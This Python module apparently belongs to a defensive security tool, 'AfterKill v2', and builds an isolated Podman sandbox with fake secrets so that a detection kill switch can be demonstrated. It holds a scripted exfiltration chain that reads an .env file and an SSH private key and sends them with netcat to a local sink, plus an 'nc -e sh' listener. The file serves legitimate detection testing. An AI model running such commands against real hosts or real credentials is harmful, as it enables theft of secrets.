"""
afterkill/sandbox.py — Disposable offline Podman sandbox for AfterKill v2.

Isolation guarantees:
- Runs containers on an ``--internal`` Podman network (NO internet access).
- Mounts freshly generated fake secrets read-only from an ephemeral run dir.
- Drops all Linux capabilities, enforces ``no-new-privileges``, read-only rootfs,
  memory limit (128 MB), PID limit (64), and fast teardown (``--stop-timeout=1``).
- Local sink logs ONLY SHA-256 hashes of received bytes (never plaintext secrets).
- Teardown destroys the container and deletes the ephemeral secrets directory.
"""

from __future__ import annotations

import os
import secrets
import shutil
import subprocess
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

from afterkill.inventory import sha256_bytes, sha256_text


def _run(cmd: list[str], check: bool = True, timeout: float = 30.0) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        check=check,
        capture_output=True,
        text=True,
        timeout=timeout,
    )


def get_cgroup_inode_for_pid(pid: int) -> Optional[int]:
    """Return cgroup v2 inode ID for a running host PID."""
    try:
        with open(f"/proc/{pid}/cgroup", "r", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if line.startswith("0::"):
                    rel = line[3:].lstrip("/")
                    return (Path("/sys/fs/cgroup") / rel).stat().st_ino
    except OSError:
        return None
    return None


@dataclass
class EphemeralRunSecrets:
    """In-memory handle for ONE demo run's fake secrets (never persisted!)."""

    run_dir: Path
    secrets_dir: Path
    env_path: Path
    ssh_key_path: Path
    api_key_value: str
    api_key_fingerprint: str
    env_file_fingerprint: str
    ssh_key_value: str
    ssh_key_fingerprint: str

    def wipe_plaintext_refs(self) -> None:
        self.api_key_value = ""
        self.ssh_key_value = ""


class PodmanSandbox:
    """Manages the internal Podman network, local sink, and disposable attack container."""

    def __init__(
        self,
        state_dir: Path,
        network_name: str = "afterkill-net",
        image: str = "docker.io/library/alpine:latest",
        sink_port: int = 9000,
    ) -> None:
        self.state_dir = Path(state_dir)
        self.runs_dir = self.state_dir / "runs"
        self.runs_dir.mkdir(parents=True, exist_ok=True)
        self.network_name = network_name
        self.image = image
        self.sink_port = sink_port
        self.sink_name = "afterkill-sink"
        self.sink_ip: str = ""

    def ensure_network_and_sink(self) -> str:
        """Ensure the ``--internal`` network and local sink container are running."""
        res = _run(["podman", "network", "exists", self.network_name], check=False)
        if res.returncode != 0:
            _run(["podman", "network", "create", "--internal", self.network_name])

        # Check if sink already running on this network
        insp = _run(
            ["podman", "inspect", "--format", "{{.State.Running}}", self.sink_name],
            check=False,
        )
        if insp.returncode != 0 or insp.stdout.strip() != "true":
            _run(["podman", "rm", "-f", "-t", "1", self.sink_name], check=False)
            # Sink hashes received payloads in memory and emits ONLY the SHA-256 digest to stderr
            # (stderr is captured by container logs; stdout in `nc -e` goes to the client socket).
            sink_cmd = (
                f"exec nc -lk -p {self.sink_port} -e sh -c "
                "'h=$(sha256sum | cut -d\" \" -f1); echo \"SINK_RX sha256=$h\" >&2'"
            )
            _run([
                "podman", "run", "-d",
                "--name", self.sink_name,
                "--network", self.network_name,
                "--read-only",
                "--tmpfs", "/tmp:rw,noexec,nosuid,size=8m",
                "--cap-drop=ALL",
                "--security-opt=no-new-privileges",
                "--memory=64m",
                "--pids-limit=32",
                "--stop-timeout=1",
                self.image,
                "sh", "-c", sink_cmd,
            ])
            time.sleep(0.3)

        ip_res = _run([
            "podman", "inspect",
            "--format",
            f'{{{{(index .NetworkSettings.Networks "{self.network_name}").IPAddress}}}}',
            self.sink_name,
        ])
        self.sink_ip = ip_res.stdout.strip()
        if not self.sink_ip:
            raise RuntimeError("Failed to determine internal sink IP address")
        return self.sink_ip

    def stop_sink_and_network(self) -> None:
        _run(["podman", "rm", "-f", "-t", "1", self.sink_name], check=False)
        _run(["podman", "network", "rm", "-f", self.network_name], check=False)
        self.sink_ip = ""

    def read_sink_receipt_count(self) -> int:
        res = _run(["podman", "logs", self.sink_name], check=False)
        if res.returncode != 0:
            return 0
        combined = (res.stdout or "") + "\n" + (res.stderr or "")
        return sum(1 for line in combined.splitlines() if line.startswith("SINK_RX sha256="))

    def read_latest_sink_hash(self) -> str:
        res = _run(["podman", "logs", self.sink_name], check=False)
        if res.returncode != 0:
            return ""
        combined = (res.stdout or "") + "\n" + (res.stderr or "")
        hashes = [
            line.split("sha256=", 1)[1].strip()
            for line in combined.splitlines()
            if line.startswith("SINK_RX sha256=")
        ]
        return hashes[-1] if hashes else ""

    def prepare_fake_secrets(self, run_id: str) -> EphemeralRunSecrets:
        """Create fresh disposable fake .env and fake ed25519 SSH key for *run_id*."""
        run_dir = self.runs_dir / run_id
        secrets_dir = run_dir / "secrets"
        secrets_dir.mkdir(parents=True, exist_ok=True)
        os.chmod(run_dir, 0o700)
        os.chmod(secrets_dir, 0o755)  # container non-root/root read-only bind

        api_key = f"ak_fake_{secrets.token_urlsafe(24)}"
        env_path = secrets_dir / ".env"
        env_bytes = f"FAKE_DEMO_API_KEY={api_key}\nFAKE_SERVICE=demo-api\n".encode("utf-8")
        env_path.write_bytes(env_bytes)
        os.chmod(env_path, 0o444)

        ssh_key_path = secrets_dir / "id_ed25519"
        # Generate a disposable fake SSH keypair via ssh-keygen (never touches ~/.ssh)
        _run([
            "ssh-keygen", "-q", "-t", "ed25519", "-N", "",
            "-C", "afterkill-fake-demo@local",
            "-f", str(ssh_key_path),
        ])
        ssh_bytes = ssh_key_path.read_bytes()
        os.chmod(ssh_key_path, 0o444)
        pub_path = secrets_dir / "id_ed25519.pub"
        if pub_path.exists():
            os.chmod(pub_path, 0o444)

        return EphemeralRunSecrets(
            run_dir=run_dir,
            secrets_dir=secrets_dir,
            env_path=env_path,
            ssh_key_path=ssh_key_path,
            env_file_fingerprint=sha256_bytes(env_bytes),
            api_key_value=api_key,
            api_key_fingerprint=sha256_text(api_key),
            ssh_key_value=ssh_bytes.decode("utf-8"),
            ssh_key_fingerprint=sha256_bytes(ssh_bytes),
        )

    def start_container(self, run_id: str, secrets_dir: Path) -> tuple[str, int, int]:
        """Start a fresh disposable offline container; return ``(container_id, pid, cgroup_id)``."""
        cname = f"afterkill-sbx-{run_id}"
        _run(["podman", "rm", "-f", "-t", "1", cname], check=False)
        res = _run([
            "podman", "run", "-d",
            "--name", cname,
            "--network", self.network_name,
            "--read-only",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=16m",
            "--cap-drop=ALL",
            "--security-opt=no-new-privileges",
            "--memory=128m",
            "--pids-limit=64",
            "--stop-timeout=1",
            "-v", f"{secrets_dir}:/sandbox/secrets:ro",
            self.image,
            "sh", "-c", "exec sleep 60",
        ])
        cid = res.stdout.strip()
        pid_res = _run(["podman", "inspect", "--format", "{{.State.Pid}}", cname])
        pid = int(pid_res.stdout.strip())
        cgid = get_cgroup_inode_for_pid(pid)
        if not cgid:
            self.destroy_container(run_id, secrets_dir.parent)
            raise RuntimeError(f"Could not resolve cgroup v2 inode for container {cname} (pid={pid})")
        return cid, pid, cgid

    def run_predefined_attack(self, run_id: str, sink_ip: str, wait_seconds: float = 0.0) -> subprocess.Popen[str]:
        """Launch the fixed multi-process exfiltration chain inside the sandbox container.

        Parent sh forks:
          1) reader child (cat .env + cat id_ed25519)
          2) sleeps 2.3s (proving correlation beyond the v1 2-second window)
          3) exfil child (nc to internal sink ONLY — no internet possible)
          4) lingering beacon child (sleep 30) so the cgroup-scoped kill switch
             visibly terminates the active attacker tree.
        """
        cname = f"afterkill-sbx-{run_id}"
        script = (
            "sh -c 'cat /sandbox/secrets/.env /sandbox/secrets/id_ed25519 > /tmp/staged.dat'; "
            "sleep 2.3; "
            f"sh -c 'nc -w 2 {sink_ip} {self.sink_port} < /tmp/staged.dat'; "
            "rm -f /tmp/staged.dat; "
            "exec sleep 30"
        )
        proc = subprocess.Popen(
            ["podman", "exec", cname, "sh", "-c", script],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            text=True,
        )
        if wait_seconds > 0:
            time.sleep(wait_seconds)
        return proc

    def destroy_container(self, run_id: str, run_dir: Optional[Path] = None) -> None:
        """Destroy sandbox container and remove ephemeral fake secrets directory."""
        cname = f"afterkill-sbx-{run_id}"
        _run(["podman", "rm", "-f", "-t", "1", cname], check=False)
        target_dir = run_dir or (self.runs_dir / run_id)
        if target_dir.exists() and str(target_dir).startswith(str(self.runs_dir)):
            shutil.rmtree(target_dir, ignore_errors=True)

    def cleanup_stale_sandboxes(self) -> int:
        res = _run(["podman", "ps", "-aq", "--filter", "name=afterkill-sbx-"], check=False)
        ids = [line.strip() for line in res.stdout.splitlines() if line.strip()]
        for cid in ids:
            _run(["podman", "rm", "-f", "-t", "1", cid], check=False)
        if self.runs_dir.exists():
            for child in self.runs_dir.iterdir():
                if child.is_dir():
                    shutil.rmtree(child, ignore_errors=True)
        return len(ids)

    def verify_no_internet(self, run_id: str) -> bool:
        """Return True if outbound internet is unreachable from the sandbox container."""
        cname = f"afterkill-sbx-{run_id}"
        res = _run(
            ["podman", "exec", cname, "wget", "-T", "2", "-qO-", "http://1.1.1.1"],
            check=False,
            timeout=10.0,
        )
        return res.returncode != 0
